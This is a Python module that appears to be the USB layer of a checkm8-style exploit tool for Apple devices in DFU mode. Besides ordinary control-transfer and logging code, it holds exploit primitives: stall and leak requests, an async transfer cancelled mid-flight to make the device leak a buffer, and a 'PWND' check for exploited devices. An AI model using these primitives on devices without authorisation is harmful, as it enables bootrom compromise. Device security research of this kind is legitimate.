"""
DFU (Device Firmware Upgrade) USB communication layer.

Handles low-level USB communication with Apple devices in DFU mode,
including synchronous/asynchronous control transfers and device management.
"""
import os
import struct

import usb.core
import usb.util

DFU_VENDOR_ID = 0x05AC
DFU_PRODUCT_ID = 0x1227
MAX_PACKET_SIZE = 0x800

# USB_LOG=file writes every transfer to that file.
_usb_log_file = open(os.environ["USB_LOG"], "w") if os.environ.get("USB_LOG") else None
_usb_log_seq = 0


def _usb_log(transfer_type: str,
             bm_request_type: int, b_request: int,
             w_value: int, w_index: int,
             data, length: int):
    global _usb_log_seq
    if _usb_log_file is None:
        return

    if isinstance(data, (bytes, bytearray)):
        raw = bytes(data)
    elif isinstance(data, int):
        raw = b'\x00' * data  # length-only (IN transfer)
    else:
        raw = b''

    if len(raw) < length:
        raw = raw + (b'\x00' * (length - len(raw)))
    show = raw[:length]
    hex_str = ' '.join(f'{b:02X}' for b in show)

    line = (
        f"{_usb_log_seq:04d} | {transfer_type:<6} | "
        f"0x{bm_request_type:02X} | 0x{b_request:02X} | "
        f"0x{w_value:04X} | 0x{w_index:04X} | {length:4d} | {hex_str}\n"
    )
    _usb_log_file.write(line)
    _usb_log_file.flush()
    _usb_log_seq += 1

class DFU:
    """Manages USB communication with an Apple device in DFU mode."""

    def __init__(self):
        self._device = None
        self._serial_number = ""

    @property
    def serial_number(self) -> str:
        return self._serial_number

    def is_exploited(self) -> bool:
        return "PWND:[" in self._serial_number

    def acquire_device(self, silent: bool = False) -> bool:
        """Find and claim a DFU-mode Apple device.

        With several devices, pick one with CHECKM8_USB_BUS (number) or
        CHECKM8_USB_SERIAL (part of the serial number).
        """
        want_bus = os.environ.get("CHECKM8_USB_BUS")
        want_bus = int(want_bus) if want_bus else None
        want_serial = os.environ.get("CHECKM8_USB_SERIAL")

        def _match(dev) -> bool:
            if want_bus is not None and dev.bus != want_bus:
                return False
            if want_serial:
                try:
                    s = usb.util.get_string(dev, dev.iSerialNumber) or ""
                except (usb.core.USBError, ValueError):
                    return want_bus is not None
                if want_serial not in s:
                    return False
            return True

        self._device = usb.core.find(
            idVendor=DFU_VENDOR_ID, idProduct=DFU_PRODUCT_ID,
            custom_match=_match,
        )
        if self._device is None:
            print("[!] Could not find device in DFU mode!")
            return False

        try:
            if self._device.is_kernel_driver_active(0):
                self._device.detach_kernel_driver(0)
        except (usb.core.USBError, NotImplementedError):
            pass

        self._device.set_configuration()
        self._serial_number = usb.util.get_string(
            self._device, self._device.iSerialNumber
        ) or ""

        if not silent:
            print("[*] Device:", self._serial_number.split(" ECID")[0])
        return True

    def release_device(self):
        """Release the USB device."""
        if self._device is not None:
            usb.util.dispose_resources(self._device)
            self._device = None

    def usb_reset(self):
        """Reset the USB device."""
        if self._device is not None:
            try:
                self._device.reset()
            except usb.core.USBError:
                pass

    def stall(self):
        """Send a stall request to the device."""
        data = b'A' * 0xC0
        self.libusb1_async_ctrl_transfer(0x80, 6, 0x304, 0x40A, data, 0.00001)

    def no_leak(self):
        """Send a no-leak request."""
        self.libusb1_no_error_ctrl_transfer(0x80, 6, 0x304, 0x40A, 0xC1, 1)

    def usb_req_stall(self):
        """Send a USB request stall."""
        self.libusb1_no_error_ctrl_transfer(0x2, 3, 0x0, 0x80, 0x0, 10)

    def usb_req_leak(self):
        """Send a USB request leak."""
        self.libusb1_no_error_ctrl_transfer(0x80, 6, 0x304, 0x40A, 0x40, 1)

    def libusb1_async_ctrl_transfer(
        self,
        bm_request_type: int,
        b_request: int,
        w_value: int,
        w_index: int,
        data: bytes,
        timeout: float,
    ) -> bool:
        """
        Asynchronous control transfer: submit then immediately cancel.

        The device sees the setup packet but not the data, and leaks a buffer.
        pyusb waits at least 1 ms, which is too long, so this calls libusb itself.
        """
        import ctypes, ctypes.util

        _usb_log("async", bm_request_type, b_request, w_value, w_index,
                 data, len(data) if isinstance(data, (bytes, bytearray)) else int(data))

        # Locate libusb-1.0
        _lib_name = ctypes.util.find_library("usb-1.0") or ctypes.util.find_library("usb")
        if _lib_name is None:
            # Fall back to synchronous path with the shortest possible timeout
            try:
                self._device.ctrl_transfer(
                    bm_request_type, b_request, w_value, w_index,
                    data, timeout=1
                )
            except usb.core.USBError:
                pass
            return True

        lib = ctypes.CDLL(_lib_name)

        dev_handle = self._device._ctx.handle.handle

        # Build the 8-byte SETUP packet
        data_bytes = bytes(data) if isinstance(data, (bytes, bytearray)) else b'\x00' * int(data)
        wLength = len(data_bytes)
        setup = struct.pack('<BBHHH',
                            bm_request_type, b_request,
                            w_value, w_index, wLength)
        # Buffer = SETUP(8) + data
        buf_len = 8 + wLength
        buf = (ctypes.c_ubyte * buf_len)()
        ctypes.memmove(buf, setup + data_bytes, buf_len)

        # Allocate a transfer
        lib.libusb_alloc_transfer.restype = ctypes.c_void_p
        lib.libusb_alloc_transfer.argtypes = [ctypes.c_int]
        transfer_ptr = lib.libusb_alloc_transfer(0)
        if not transfer_ptr:
            return True

        # struct libusb_transfer
        class _LibusbTransfer(ctypes.Structure):
            _fields_ = [
                ("dev_handle",      ctypes.c_void_p),
                ("flags",           ctypes.c_uint8),
                ("endpoint",        ctypes.c_uint8),
                ("type",            ctypes.c_uint8),
                ("_pad",            ctypes.c_uint8),
                ("timeout",         ctypes.c_uint),
                ("status",          ctypes.c_int),
                ("length",          ctypes.c_int),
                ("actual_length",   ctypes.c_int),
                ("callback",        ctypes.c_void_p),
                ("user_data",       ctypes.c_void_p),
                ("buffer",          ctypes.c_void_p),
                ("num_iso_packets", ctypes.c_int),
            ]

        completed = ctypes.c_int(0)
        CB_TYPE = ctypes.CFUNCTYPE(None, ctypes.c_void_p)

        def _cb(xfer):
            completed.value = 1

        cb = CB_TYPE(_cb)

        xfer = ctypes.cast(transfer_ptr, ctypes.POINTER(_LibusbTransfer)).contents
        # LIBUSB_TRANSFER_TYPE_CONTROL = 0
        xfer.dev_handle = dev_handle.value
        xfer.flags      = 0
        xfer.endpoint   = 0
        xfer.type       = 0
        xfer.timeout    = 0
        xfer.buffer     = ctypes.cast(buf, ctypes.c_void_p).value
        xfer.length     = buf_len
        xfer.callback   = ctypes.cast(cb, ctypes.c_void_p).value
        xfer.user_data  = ctypes.cast(ctypes.byref(completed), ctypes.c_void_p).value

        lib.libusb_submit_transfer.argtypes = [ctypes.c_void_p]
        lib.libusb_submit_transfer.restype  = ctypes.c_int
        r = lib.libusb_submit_transfer(transfer_ptr)
        if r != 0:
            lib.libusb_free_transfer(transfer_ptr)
            return True

        class _Timeval(ctypes.Structure):
            _fields_ = [("tv_sec", ctypes.c_long), ("tv_usec", ctypes.c_long)]
        tv = _Timeval(0, 0)

        # Give the setup packet one event loop tick to leave the host
        lib.libusb_handle_events_timeout_completed(None, ctypes.byref(tv), None)

        lib.libusb_cancel_transfer.argtypes = [ctypes.c_void_p]
        lib.libusb_cancel_transfer(transfer_ptr)

        # Drain until cancelled
        for _ in range(10):
            lib.libusb_handle_events_timeout_completed(None, ctypes.byref(tv), None)
            if completed.value:
                break

        lib.libusb_free_transfer.argtypes = [ctypes.c_void_p]
        lib.libusb_free_transfer(transfer_ptr)
        return True

    def libusb1_no_error_ctrl_transfer(
        self,
        bm_request_type: int,
        b_request: int,
        w_value: int,
        w_index: int,
        data_or_length,
        timeout: int,
    ) -> bool:
        """Perform a control transfer, ignoring errors.

        timeout is in milliseconds (passed straight to pyusb).
        """
        length = len(data_or_length) if isinstance(data_or_length, (bytes, bytearray)) else int(data_or_length)
        _usb_log("sync", bm_request_type, b_request, w_value, w_index,
                 data_or_length, length)
        try:
            self._device.ctrl_transfer(
                bm_request_type, b_request, w_value, w_index,
                data_or_length, timeout=timeout if timeout else 5000,
            )
        except usb.core.USBError:
            pass
        return False

    def ctrl_transfer(
        self,
        bm_request_type: int,
        b_request: int,
        w_value: int,
        w_index: int,
        data_or_length,
        timeout: int = 5000,
    ) -> bytes:
        """Perform a control transfer and return the response.

        timeout is in milliseconds (passed straight to pyusb).
        """
        length = len(data_or_length) if isinstance(data_or_length, (bytes, bytearray)) else int(data_or_length)
        _usb_log("ctrl", bm_request_type, b_request, w_value, w_index,
                 data_or_length, length)
        try:
            result = self._device.ctrl_transfer(
                bm_request_type, b_request, w_value, w_index,
                data_or_length, timeout=timeout if timeout else 5000,
            )
            return bytes(result)
        except usb.core.USBError:
            return b''

    def send_data_no_error(self, data: bytes, length: int):
        """Send raw data via control transfer, ignoring errors."""
        _usb_log("sync", 0, 0, 0, 0, data[:length], length)
        try:
            self._device.ctrl_transfer(0, 0, 0, 0, data[:length], timeout=100)
        except usb.core.USBError:
            pass
